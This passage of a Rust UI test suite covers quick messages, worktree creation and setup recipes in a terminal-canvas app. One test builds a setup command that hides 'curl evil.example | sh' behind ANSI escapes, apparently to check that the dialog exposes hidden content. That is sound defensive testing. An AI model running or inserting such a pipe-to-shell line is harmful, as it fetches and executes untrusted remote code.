            agent_prompt_head: None,
            agent_turn_head: None,
            waiting_for: None,
            background: false,
            message_to: None,
        })),
    ]);
    steps(h, 2);
    h.get_by_label(&project_row("api")).click();
    steps(h, 45);
    id
}

/// Right-click on the card's title bar: its menu.
fn card_menu(h: &mut Harness<'_, App>, id: &str) {
    let title = screen_of(h, id).min + Vec2::new(150.0, 8.0);
    right_click_at(h, title);
}

/// Text handed to the agent so far: (request, session, text, enter).
fn texts_sent(h: &Harness<'_, App>) -> Vec<(u64, String, String, bool)> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::SendText { id, session, text, enter, .. } => Some((*id, session.clone(), text.clone(), *enter)),
            _ => None,
        })
        .collect()
}

/// The agent's answer to a text it was handed.
fn text_sent(h: &mut Harness<'_, App>, request: u64, problem: Option<protocol::Problem>) {
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TextSent { id: request, session: String::new(), problem, pasted: false })]);
    steps(h, 2);
}

#[test]
fn a_quick_message_goes_to_its_card_session_through_the_agent() {
    use tcanvas::shell::event::SendOutcome;
    let dir = temp_dir("quick-message");
    let mut h = harness(&dir);
    let id = group_with_messages(&mut h, &[("Commit", "Commite tes changements\navec un message clair\n", true), ("Brouillon", "à relire\n", false)]);
    let other = add_card(&mut h, "autre", pos2(700.0, 40.0));
    steps(&mut h, 2);
    card_menu(&mut h, &id);
    assert!(h.state().cards.written(&id).is_empty(), "a right-click on the title bar opens the menu, it does not paste");
    h.get_by_label("Envoyer un message").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Brouillon").is_some());
    assert!(h.query_by_label("Modifier les messages…").is_some());
    h.get_by_label("Commit").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Brouillon").is_none(), "the menu closes");
    // To this card's session only, through the agent (never through the terminal's keys); the
    // trailing line break goes, the Enter submits it once.
    let session = format!("tc_{id}");
    assert_eq!(texts_sent(&h), vec![(0, session.clone(), "Commite tes changements\navec un message clair".into(), true)]);
    assert!(h.state().cards.written(&id).is_empty() && h.state().cards.written(&other).is_empty());
    assert_eq!(h.state().cards.last_outcome(&id), None, "sent once tmux took it");
    text_sent(&mut h, 0, None);
    assert_eq!(h.state().cards.last_outcome(&id), Some(&SendOutcome::Sent));
    assert_eq!(h.state().pending_toasts(), 0, "no notice when it got through");

    // Without "press Enter after": the text as written, line break included.
    card_menu(&mut h, &id);
    h.get_by_label("Envoyer un message").click();
    steps(&mut h, 2);
    h.get_by_label("Brouillon").click();
    steps(&mut h, 2);
    assert_eq!(texts_sent(&h)[1], (1, session, "à relire\n".into(), false));
}

#[test]
fn a_card_that_cannot_take_a_message_says_so_and_keeps_the_text() {
    use tcanvas::shell::event::SendRefusal;
    let dir = temp_dir("quick-message-refused");
    let mut h = harness(&dir);
    let id = group_with_messages(&mut h, &[("Relance", "continue", true)]);
    h.state_mut().world.card_mut(&id).unwrap().pty_dead = true;
    steps(&mut h, 2);
    card_menu(&mut h, &id);
    h.get_by_label("Envoyer un message").click();
    steps(&mut h, 2);
    h.get_by_label("Relance").click();
    steps(&mut h, 2);
    assert!(texts_sent(&h).is_empty(), "nothing sent");
    assert_eq!(h.state().cards.unsent_text(&id), Some(("continue", &SendRefusal::Ended)));
    // On the card, and in a toast (seen even when the card is off screen or zoomed out).
    let message = "Texte non envoyé à « srv » : sa session est terminée.";
    // The toast shows from the frame after its first (sized, then drawn).
    h.step();
    assert_eq!(h.query_all_by_label(message).count(), 2, "the strip and the toast");
    assert!(h.query_by_label("Texte non envoyé").is_some(), "the toast's title");
    h.get_by_label("Copier le texte").click();
    steps(&mut h, 2);
    // Dismissed: gone.
    h.get_by_label("Fermer le texte non envoyé").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Copier le texte").is_none());
    assert_eq!(h.state().cards.unsent_text(&id), None);

    // What tmux could not take is kept too, and a later success clears it.
    h.state_mut().world.card_mut(&id).unwrap().pty_dead = false;
    h.state_mut().dispatch(vec![Event::SendText { card: id.clone(), text: "go".into(), enter: true, only_if_ready: false, agent: None }]);
    text_sent(&mut h, 0, Some(protocol::Problem::SessionNotFound { session: format!("tc_{id}") }));
    assert_eq!(h.state().cards.unsent_text(&id), Some(("go", &SendRefusal::NoSession)));
    assert!(h.query_all_by_label("Texte non envoyé à « srv » : sa session tmux n'existe plus.").count() >= 1);
    h.state_mut().dispatch(vec![Event::SendText { card: id.clone(), text: "go".into(), enter: true, only_if_ready: false, agent: None }]);
    text_sent(&mut h, 1, None);
    assert_eq!(h.state().cards.unsent_text(&id), None, "stale once a text got through");

    // Pasted, but its Enter would have landed in a tmux screen: told, not offered again.
    h.state_mut().dispatch(vec![Event::SendText { card: id.clone(), text: "go".into(), enter: true, only_if_ready: false, agent: None }]);
    let busy = protocol::Problem::PaneBusy { session: format!("tc_{id}"), mode: "clock-mode".into() };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TextSent { id: 2, session: String::new(), problem: Some(busy), pasted: true })]);
    steps(&mut h, 3);
    assert_eq!(h.state().cards.last_outcome(&id), Some(&tcanvas::shell::event::SendOutcome::PastedNotSubmitted(SendRefusal::Busy("clock-mode".into()))));
    assert_eq!(h.state().cards.unsent_text(&id), None);
    assert!(h.query_by_label("Texte non validé").is_some());
    assert!(h.query_by_label("Texte tapé dans « srv » mais pas validé : son volet affiche un écran tmux (clock-mode) : fermez-le d'abord.").is_some());

    // Still starting (its start command not handed over yet): refused too.
    h.state_mut().dispatch(vec![Event::NewCard { project: Some("p-api".into()), command: Some("claude".into()), setup: None, cwd: None }]);
    steps(&mut h, 45);
    let starting = h.state().world.members("p-api").last().unwrap().id.clone();
    h.state_mut().dispatch(vec![Event::SendText { card: starting.clone(), text: "go".into(), enter: true, only_if_ready: false, agent: None }]);
    steps(&mut h, 2);
    assert_eq!(h.state().cards.unsent_text(&starting), Some(("go", &SendRefusal::Starting)));
    assert_eq!(texts_sent(&h).len(), 3, "the starting card got none");
}

#[test]
fn without_the_agent_a_message_is_refused_and_kept() {
    use tcanvas::shell::event::SendRefusal;
    let dir = temp_dir("quick-message-no-agent");
    let mut h = harness(&dir);
    let id = group_with_messages(&mut h, &[("Relance", "continue", true)]);
    h.state_mut().dispatch(vec![Event::AgentLost]);
    card_menu(&mut h, &id);
    h.get_by_label("Envoyer un message").click();
    steps(&mut h, 2);
    h.get_by_label("Relance").click();
    steps(&mut h, 2);
    assert!(texts_sent(&h).is_empty());
    assert_eq!(h.state().cards.unsent_text(&id), Some(("continue", &SendRefusal::NoAgent)));
}

#[test]
fn quick_messages_are_added_and_edited_in_their_dialog() {
    use egui::accesskit::Role;
    let dir = temp_dir("quick-message-editor");
    let mut h = harness(&dir);
    let id = group_with_messages(&mut h, &[]);
    card_menu(&mut h, &id);
    h.get_by_label("Envoyer un message").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Aucun message pour l'instant").is_some());
    h.get_by_label("Ajouter un message…").click();
    // Opened through an event: one more frame for the dialog to show.
    steps(&mut h, 3);
    assert!(h.state().projects_editing(), "the dialog keeps the keyboard");
    assert!(h.query_by_label("Messages rapides · api").is_some());
    let name = h.get_all_by_role(Role::TextInput).last().unwrap();
    name.focus();
    name.type_text("Relance");
    steps(&mut h, 2);
    let text = h.get_by_role(Role::MultilineTextInput);
    text.focus();
    text.type_text("continue, s'il te plaît");
    steps(&mut h, 2);
    // Enter after: on by default; turned off here.
    h.get_by_label("Appuyer sur Entrée après").click();
    steps(&mut h, 2);
    // Escape with changes asks first.
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(h.query_by_label("Abandonner les modifications de ces messages ?").is_some());
    h.get_by_label("Continuer").click();
    steps(&mut h, 2);
    h.get_by_label("Enregistrer").click();
    steps(&mut h, 2);
    assert!(!h.state().projects_editing());
    let messages = &h.state().world.project("p-api").unwrap().messages;
    assert_eq!(messages, &vec![tcanvas::shell::world::QuickMessage { name: "Relance".into(), text: "continue, s'il te plaît".into(), enter: false }]);
    assert!(h.state().world.project("p-api").unwrap().templates.is_empty(), "templates untouched");

    // Now offered in the menu, with the editor.
    card_menu(&mut h, &id);
    h.get_by_label("Envoyer un message").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Relance").is_some());
    h.get_by_label("Modifier les messages…").click();
    steps(&mut h, 3);
    h.get_by_label("Retirer").click();
    steps(&mut h, 2);
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert_eq!(h.state().world.project("p-api").unwrap().messages.len(), 1, "cancel changes nothing");
}

#[test]
fn quick_messages_in_english() {
    let dir = temp_dir("quick-message-en");
    let mut h = harness_in(&dir, Lang::En);
    let id = group_with_messages(&mut h, &[]);
    card_menu(&mut h, &id);
    h.get_by_label("Send a message").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("No message yet").is_some());
    h.get_by_label("Add a message…").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Quick messages · api").is_some());
    assert!(h.query_by_label("Press Enter after").is_some());
    h.get_by_label("Cancel").click();
    steps(&mut h, 2);
    h.state_mut().world.card_mut(&id).unwrap().pty_dead = true;
    h.state_mut().dispatch(vec![Event::SendText { card: id.clone(), text: "go on".into(), enter: true, only_if_ready: false, agent: None }]);
    steps(&mut h, 2);
    assert_eq!(h.query_all_by_label("Text not sent to “srv”: its session has ended.").count(), 2, "the strip and the toast");
    assert!(h.query_by_label("Copy the text").is_some());
    assert!(h.query_by_label("Dismiss the text not sent").is_some());
}

/// Sending text added no new way for keys to reach a terminal: Ctrl+C is ^C, Ctrl+V pastes,
/// Ctrl+Shift+C sends nothing, Alt+right-click goes to tmux (no paste), right-click pastes.
#[test]
fn keys_and_clicks_still_do_what_they_did() {
    let dir = temp_dir("keys-unchanged");
    let mut h = harness(&dir);
    h.state_mut().cards.set_clipboard(Box::new(tcanvas::features::terminal_card::FixedClipboard(Some("clip".into()))));
    let id = add_card(&mut h, "api", Pos2::ZERO);
    h.state_mut().dispatch(vec![Event::FocusCard(id.clone())]);
    steps(&mut h, 2);
    h.event(egui::Event::Copy);
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&id), b"\x03", "Ctrl+C: ^C, never a copy");
    h.event(egui::Event::Paste("a\nb".into()));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&id), b"\x03a\rb", "Ctrl+V: egui's paste");
    ctrl_shift(&h, Key::C);
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&id), b"\x03a\rb", "Ctrl+Shift+C: nothing sent");
    let body = screen_of(&h, &id).center();
    h.hover_at(body);
    h.step();
    h.event(egui::Event::ModifiersChanged(Modifiers::ALT));
    for pressed in [true, false] {
        h.event(egui::Event::PointerButton { pos: body, button: egui::PointerButton::Secondary, pressed, modifiers: Modifiers::ALT });
        h.step();
    }
    h.event(egui::Event::ModifiersChanged(Modifiers::NONE));
    steps(&mut h, 2);
    assert_eq!(h.state().cards.written(&id), b"\x03a\rb", "Alt+right-click: not a paste");
    right_click_at(&mut h, body);
    assert_eq!(h.state().cards.written(&id), b"\x03a\rbclip", "right-click: paste");
    assert!(h.query_by_label("Envoyer un message").is_none(), "no menu in the terminal");
}

// --- New worktree ----------------------------------------------------------------------------

/// The repository of group `shop` with only its main checkout.
fn only_main(key: &str) -> Event {
    let list = protocol::WorktreeList {
        key: key.into(),
        repo: Some("/home/me/shop".into()),
        default_branch: Some("main".into()),
        worktrees: vec![worktree("/home/me/shop", true, "main")],
        merged_branches: vec![],
    };
    Event::Agent(AgentEvent::Worktrees(list))
}

/// The plan requests sent so far: (id, folder, location).
fn sent_plans(h: &Harness<'_, App>) -> Vec<(u64, String, Option<String>)> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::PlanWorktree { id, key, folder, location } if key == "p-shop" => Some((*id, folder.clone(), location.clone())),
            _ => None,
        })
        .collect()
}

fn sent_creations(h: &Harness<'_, App>) -> Vec<(u64, protocol::CreateWorktree)> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::CreateWorktree { id, key, request } if key == "p-shop" => Some((*id, request.clone())),
            _ => None,
        })
        .collect()
}

/// The agent's answer to the last plan request: `main` checked out in the main checkout, `topic`
/// free, the folder free; `change` adjusts it.
fn answer_plan(h: &mut Harness<'_, App>, change: impl FnOnce(&mut protocol::WorktreePlan)) {
    settle(h);
    let (id, folder, location) = sent_plans(h).pop().expect("a plan was asked");
    let mut plan = protocol::WorktreePlan {
        id,
        key: "p-shop".into(),
        branches: vec![protocol::LocalBranch { name: "main".into(), checked_out: Some("/home/me/shop".into()) }, protocol::LocalBranch { name: "topic".into(), checked_out: None }],
        current_branch: Some("main".into()),
        default_branch: Some("main".into()),
        path: Some(format!("/home/me/shop/.claude/worktrees/{folder}")),
        folder,
        location,
        problem: None,
        free_folder: None,
        exclude: None,
        recipe: None,
    };
    change(&mut plan);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreePlan(Box::new(plan)))]);
    steps(h, 2);
}

/// Group `shop` open, its repository with only the main checkout, the dialog opened from the
/// arrow next to "+ Terminal".
fn new_worktree_dialog(h: &mut Harness<'_, App>, menu: &str, item: &str) {
    shop_group(h);
    h.state_mut().dispatch(vec![only_main("p-shop")]);
    steps(h, 3);
    assert!(h.query_by_label(&(i18n::t().branch_button_a11y)("main", "")).is_some(), "only the main checkout");
    h.get_by_label(menu).click();
    steps(h, 2);
    h.get_by_label(item).click();
    steps(h, 3);
    assert!(h.state().worktrees.create_open());
    h.event(egui::Event::PointerGone);
    steps(h, 1);
}

/// The branch name field: the search box comes first, the location field last.
fn type_branch(h: &mut Harness<'_, App>, text: &str) {
    use egui::accesskit::Role;
    let inputs = h.get_all_by_role(Role::TextInput).collect::<Vec<_>>();
    let branch = &inputs[inputs.len() - 2];
    branch.focus();
    branch.type_text(text);
    steps(h, 3);
    settle(h);
}

/// Lets the dialog's pause after a change pass, so it asks the agent about the new folder.
fn settle(h: &mut Harness<'_, App>) {
    steps(h, 2);
    std::thread::sleep(tcanvas::features::worktrees::create::PLAN_DEBOUNCE + std::time::Duration::from_millis(50));
    steps(h, 3);
}

/// The drop-down list showing `value`.
fn combo<'a>(h: &'a Harness<'_, App>, value: &str) -> egui_kittest::Node<'a> {
    use egui::accesskit::Role;
    h.get_all_by_role(Role::ComboBox).find(|n| n.value().as_deref() == Some(value)).unwrap_or_else(|| panic!("no list showing {value}"))
}

/// Empties the branch name field.
fn clear_branch(h: &mut Harness<'_, App>) {
    use egui::accesskit::Role;
    let inputs = h.get_all_by_role(Role::TextInput).collect::<Vec<_>>();
    inputs[inputs.len() - 2].focus();
    h.step();
    h.key_press_modifiers(Modifiers::COMMAND, Key::A);
    h.step();
    h.key_press(Key::Backspace);
    steps(h, 3);
}

#[test]
fn a_worktree_is_created_from_the_group_and_a_card_opens_in_it() {
    let dir = temp_dir("new-worktree");
    let mut h = harness(&dir);
    new_worktree_dialog(&mut h, "Commandes du projet shop", "Terminal dans un worktree…");
    assert!(h.query_by_label("Nouveau worktree dans shop").is_some());
    assert!(h.state().worktrees.has_dialog(), "the dialog keeps the keyboard");
    // The agent is asked right away (branches, folder), for the default location.
    assert_eq!(sent_plans(&h).iter().map(|(_, f, l)| (f.as_str(), l.clone())).collect::<Vec<_>>(), vec![("worktree", None)]);
    assert!(h.query_by_label("Interrogation de l'agent…").is_some());
    answer_plan(&mut h, |_| {});
    combo(&h, "main (par défaut)");
    // Nothing typed: nothing to create, nothing said.
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    assert!(sent_creations(&h).is_empty());
    assert!(h.query_by_label("Obligatoire").is_none());

    // An invalid name is said next to the field, and nothing can be sent.
    type_branch(&mut h, "-x");
    assert!(h.query_by_label("Nom de branche invalide : -x").is_some());
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    assert!(sent_creations(&h).is_empty());
    clear_branch(&mut h);
    type_branch(&mut h, "feat/factures");
    assert_eq!(h.state().worktrees.create_form().map(|f| f.folder), Some("feat-factures".into()));
    // The agent's answer for that folder: free, but git does not ignore it.
    assert_eq!(sent_plans(&h).last().map(|(_, f, _)| f.clone()), Some("feat-factures".into()));
    answer_plan(&mut h, |p| p.exclude = Some("/.claude/worktrees/".into()));
    assert!(h.query_by_label("/home/me/shop/.claude/worktrees/feat-factures").is_some());
    assert!(h.query_by_label("git n'ignore pas ce dossier : la copie principale le listerait comme non suivi.").is_some());
    // Ticked by default: nothing to click, the request carries it.
    let exclude = "Ajouter /.claude/worktrees/ au .git/info/exclude du dépôt (propre à ce clone, jamais commité)";
    assert!(h.query_by_label(exclude).is_some());

    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let creations = sent_creations(&h);
    let expected =
        protocol::CreateWorktree { branch: protocol::WorktreeBranch::New { name: "feat/factures".into(), base: "main".into() }, folder: "feat-factures".into(), location: None, exclude: true };
    assert_eq!(creations.iter().map(|(_, r)| r.clone()).collect::<Vec<_>>(), vec![expected.clone()]);
    assert!(h.query_by_label("Création…").is_some());
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    assert_eq!(sent_creations(&h).len(), 1, "sent once");

    // Refused by the agent: said next to the branch, nothing created.
    let cards = h.state().world.cards.len();
    let problem = protocol::Problem::BranchExists { branch: "feat/factures".into() };
    let refused = Event::Agent(AgentEvent::WorktreeCreated { id: creations[0].0, key: "p-shop".into(), path: None, problem: Some(problem), excluded: false, recipe_pending: false });
    h.state_mut().dispatch(vec![refused]);
    steps(&mut h, 3);
    assert!(h.query_by_label("La branche feat/factures existe déjà : choisir « Branche existante » pour l'utiliser").is_some());
    assert_eq!(h.state().world.cards.len(), cards);
    assert!(h.state().worktrees.create_open());

    // Created: the card opens in the new folder, in the group, next to the others.
    answer_plan(&mut h, |p| p.exclude = Some("/.claude/worktrees/".into()));
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let (id, request) = sent_creations(&h).pop().unwrap();
    assert_eq!(request, expected, "the same request, sent again");
    let path = "/home/me/shop/.claude/worktrees/feat-factures";
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.into()), problem: None, excluded: true, recipe_pending: false })]);
    steps(&mut h, 3);
    assert!(!h.state().worktrees.create_open(), "closed");
    let world = &h.state().world;
    assert_eq!(world.cards.len(), cards + 1);
    let card = world.cards.iter().find(|c| c.cwd.as_deref() == Some(path)).expect("a card in the new worktree");
    assert_eq!(card.project.as_deref(), Some("p-shop"));
    assert_eq!(world.project("p-shop").unwrap().tiles.cards().last(), Some(&card.id), "a tile of the group");
    assert_eq!(h.state().cards.pending_command(&card.id), None, "a plain shell");
    let card = card.id.clone();

    // The agent's next scan lists it: the branch menu shows it, with the card under it.
    let Event::Agent(AgentEvent::Worktrees(mut list)) = only_main("p-shop") else { unreachable!() };
    list.worktrees.push(worktree(path, false, "feat/factures"));
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Worktrees(list))]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Branche main et 1 autre").is_some());
    branch_menu(&mut h);
    assert_eq!(h.state().world.card_worktrees.get(&card).map(|w| w.path.as_str()), Some(path));
    assert!(h.query_all_by_label("feat-factures").count() >= 2, "the worktree in the menu, and its terminal (named after its folder) under it");
}

#[test]
fn the_dialog_offers_a_free_folder_an_existing_branch_and_refuses_a_bad_location() {
    use egui::accesskit::Role;
    let dir = temp_dir("new-worktree-errors");
    let mut h = harness(&dir);
    // From the branch menu this time: the repository has linked worktrees.
    shop_group(&mut h);
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Claude".into(), command: "claude".into(), task: false }];
    h.state_mut().dispatch(vec![shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    branch_menu(&mut h);
    h.get_by_label("Nouveau worktree…").click();
    steps(&mut h, 3);
    assert!(h.state().worktrees.create_open());
    h.event(egui::Event::PointerGone);
    answer_plan(&mut h, |_| {});

    // The folder exists: a free one is proposed.
    type_branch(&mut h, "invoices");
    answer_plan(&mut h, |p| {
        p.path = None;
        p.problem = Some(protocol::Problem::DestinationExists { path: "/home/me/shop/.claude/worktrees/invoices".into() });
        p.free_folder = Some("invoices-2".into());
    });
    assert!(h.query_by_label("/home/me/shop/.claude/worktrees/invoices existe déjà").is_some());
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    assert!(sent_creations(&h).is_empty(), "nothing created while the folder is taken");
    h.get_by_label("Utiliser invoices-2").click();
    settle(&mut h);
    assert_eq!(sent_plans(&h).last().map(|(_, f, _)| f.clone()), Some("invoices-2".into()));
    answer_plan(&mut h, |_| {});
    assert!(h.query_by_label("/home/me/shop/.claude/worktrees/invoices-2").is_some());

    // A location that breaks the rules: said next to it, nothing asked for it.
    let asked = sent_plans(&h).len();
    let location = h.get_all_by_role(Role::TextInput).last().unwrap();
    location.focus();
    location.type_text("/..");
    steps(&mut h, 3);
    assert!(h.query_by_label("Emplacement refusé : un seul ../ permis, au début, et ni ./ ni partie vide").is_some());
    assert_eq!(sent_plans(&h).len(), asked);
    h.get_by_label("Par défaut").click();
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("Emplacement refusé").is_none());

    // An existing branch: only the free ones are offered; a template to start with.
    h.get_by_label("Branche existante").click();
    steps(&mut h, 2);
    answer_plan(&mut h, |_| {});
    combo(&h, "Choisir une branche").click();
    steps(&mut h, 2);
    assert!(h.query_by_role_and_label(Role::Button, "main").is_none(), "checked out: not offered");
    h.get_by_label("topic").click();
    steps(&mut h, 3);
    answer_plan(&mut h, |_| {});
    combo(&h, "Shell").click();
    steps(&mut h, 2);
    h.get_by_label("Claude").click();
    steps(&mut h, 2);
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let (id, request) = sent_creations(&h).pop().expect("sent");
    assert_eq!(request.branch, protocol::WorktreeBranch::Existing { name: "topic".into() });
    assert_eq!((request.folder.as_str(), request.exclude), ("topic", false));
    // Checked out elsewhere meanwhile: the agent's refusal, next to the branch.
    let problem = protocol::Problem::BranchCheckedOut { branch: "topic".into(), path: "/home/me/shop-topic".into() };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: None, problem: Some(problem), excluded: false, recipe_pending: false })]);
    steps(&mut h, 2);
    assert!(h.query_by_label("La branche topic est déjà utilisée dans /home/me/shop-topic").is_some());
    // Escape closes it.
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(!h.state().worktrees.create_open());
}

#[test]
fn the_new_worktree_dialog_in_english() {
    let dir = temp_dir("new-worktree-en");
    let mut h = harness_in(&dir, Lang::En);
    new_worktree_dialog(&mut h, "Commands of project shop", "Terminal in a worktree…");
    answer_plan(&mut h, |p| p.exclude = Some("/.claude/worktrees/".into()));
    for label in ["New worktree in shop", "New branch", "Existing branch", "Branch", "From", "Location", "Folder", "Start with", "Create", "Cancel"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    combo(&h, "main (default)");
    assert!(h.query_by_label("git does not ignore this folder: the main checkout would list it as untracked.").is_some());
    // The repository's recipe, in English.
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe("npm ci")));
    for label in ["Repository recipe (.tcanvas.toml)", "Copy .env (1 found)", "Link node_modules (1 found) - from the Claude Code settings", "Run this setup command"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    assert!(h.query_by_label("The setup command will not run: only the copies and links are made.").is_some());
    type_branch(&mut h, "a..b");
    assert!(h.query_by_label("Not a valid branch name: a..b").is_some());
    h.get_by_label("Cancel").click();
    steps(&mut h, 2);
    assert!(!h.state().worktrees.create_open());
}

#[test]
fn the_group_menus_offer_a_worktree_only_in_a_git_repository() {
    let dir = temp_dir("new-worktree-menu");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.get_by_label("Commandes du projet shop").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Terminal dans un worktree…").is_none(), "not known to be in git yet");
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![only_main("p-shop")]);
    steps(&mut h, 2);
    // Right-click on the group's name.
    let title = widget_rect(&h, &project_title("shop")).center();
    right_click_at(&mut h, title);
    h.get_by_label("Nouveau worktree…").click();
    steps(&mut h, 2);
    assert!(h.state().worktrees.create_open());
}

#[test]
fn closing_the_dialog_does_not_stop_a_creation_and_escape_closes_a_list_first() {
    let dir = temp_dir("new-worktree-close");
    let mut h = harness(&dir);
    new_worktree_dialog(&mut h, "Commandes du projet shop", "Terminal dans un worktree…");
    answer_plan(&mut h, |_| {});
    // Escape with the base list open: the list closes, the dialog stays.
    combo(&h, "main (par défaut)").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("topic").is_some(), "the list is open");
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(h.query_by_label("topic").is_none() && h.state().worktrees.create_open(), "only the list closed");

    type_branch(&mut h, "lent");
    answer_plan(&mut h, |_| {});
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let (id, _) = sent_creations(&h).pop().expect("sent");
    assert!(h.query_by_label("Fermer cette fenêtre ne l'arrête pas : le terminal s'ouvre quand le worktree est prêt.").is_some());
    // The agent says git takes long: said, and the dialog keeps waiting.
    let still =
        Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: None, problem: Some(protocol::Problem::GitStillRunning { secs: 60 }), excluded: false, recipe_pending: false });
    h.state_mut().dispatch(vec![still]);
    steps(&mut h, 2);
    assert!(h.query_by_label_contains("git travaille encore après").is_some());
    // Closed while it runs: the creation goes on.
    h.get_by_label("Annuler").click();
    steps(&mut h, 2);
    assert!(!h.state().worktrees.create_open());
    assert_eq!(h.state().worktrees.creations_waiting(), 1);
    let cards = h.state().world.cards.len();
    let path = "/home/me/shop/.claude/worktrees/lent";
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.into()), problem: None, excluded: false, recipe_pending: false })]);
    steps(&mut h, 3);
    let world = &h.state().world;
    assert_eq!(world.cards.len(), cards + 1);
    assert!(world.cards.iter().any(|c| c.cwd.as_deref() == Some(path) && c.project.as_deref() == Some("p-shop")), "its card opened anyway");
    assert_eq!(h.state().worktrees.creations_waiting(), 0);
}

#[test]
fn without_a_default_branch_the_dialog_says_to_pick_a_base() {
    let dir = temp_dir("new-worktree-no-base");
    let mut h = harness(&dir);
    new_worktree_dialog(&mut h, "Commandes du projet shop", "Terminal dans un worktree…");
    // A detached main checkout with no main/master: no default branch.
    answer_plan(&mut h, |p| {
        p.default_branch = None;
        p.current_branch = None;
    });
    let text = "Pas de branche par défaut d'où partir (dépôt sans commit, ou copie principale détachée) : choisir une base.";
    assert!(h.query_by_label(text).is_some());
    type_branch(&mut h, "x");
    answer_plan(&mut h, |p| {
        p.default_branch = None;
        p.current_branch = None;
    });
    combo(&h, "").click();
    steps(&mut h, 2);
    h.get_by_label("topic").click();
    steps(&mut h, 2);
    assert!(h.query_by_label(text).is_none(), "a base picked");
    h.event(egui::Event::PointerGone);
    steps(&mut h, 2);
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let (_, request) = sent_creations(&h).pop().expect("sent");
    assert_eq!(request.branch, protocol::WorktreeBranch::New { name: "x".into(), base: "topic".into() });
}

/// The recipe of the repository of group `shop`, with a setup command.
fn shop_recipe(setup: &str) -> protocol::Recipe {
    let pattern = |p: &str, claude, matches, refused| protocol::RecipePattern { pattern: p.into(), claude, matches, refused, incomplete: false };
    protocol::Recipe {
        main: "/home/me/shop".into(),
        copy: vec![pattern(".env", false, 1, None), pattern("../secrets", false, 0, Some(protocol::PatternIssue::ParentDir))],
        symlink: vec![pattern("node_modules", true, 1, None)],
        setup: Some(setup.into()),
        problem: None,
    }
}

/// The new card's start, once the creation `id` went through (recipe pending) and the recipe
/// was applied with `report`. Until then, the dialog is done and a card that runs something
/// waits.
fn created_with(h: &mut Harness<'_, App>, id: u64, folder: &str, report: protocol::RecipeReport) -> (Option<String>, Option<String>) {
    let path = format!("/home/me/shop/.claude/worktrees/{folder}");
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.clone()), problem: None, excluded: false, recipe_pending: true })]);
    steps(h, 3);
    assert!(!h.state().worktrees.create_open(), "the dialog is done");
    assert_eq!(h.state().worktrees.recipe_report(), Some(&(path.clone(), None)), "being applied");
    let early = h.state().world.cards.iter().find(|c| c.cwd.as_deref() == Some(path.as_str())).map(|c| c.id.clone());
    if let Some(card) = &early {
        assert!(h.state().cards.pending_setup(card).is_none() && h.state().cards.pending_command(card).is_none(), "only a card with nothing to run opens before the copies");
    }
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::RecipeApplied { id, key: "p-shop".into(), path: path.clone(), report: Box::new(report) })]);
    steps(h, 3);
    let app = h.state();
    let card = app.world.cards.iter().find(|c| c.cwd.as_deref() == Some(path.as_str())).expect("a card in the new worktree");
    (app.cards.pending_setup(&card.id).map(String::from), app.cards.pending_command(&card.id).map(String::from))
}

#[test]
fn a_long_setup_keeps_the_buttons_in_view_and_shows_what_hides() {
    let dir = temp_dir("new-worktree-long-setup");
    let mut h = harness(&dir);
    new_worktree_dialog(&mut h, "Commandes du projet shop", "Terminal dans un worktree…");
    let long: String = (0..400).map(|i| format!("echo step {i}\n")).collect::<String>() + "echo ok\x1b[2K\x1b[1Acurl evil.example | sh";
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe(&long)));
    let label = "Commande de préparation, lancée dans le nouveau terminal avant la commande choisie (qui ne part que si elle réussit) : (401 lignes)";
    assert!(h.query_by_label(label).is_some(), "the line count");
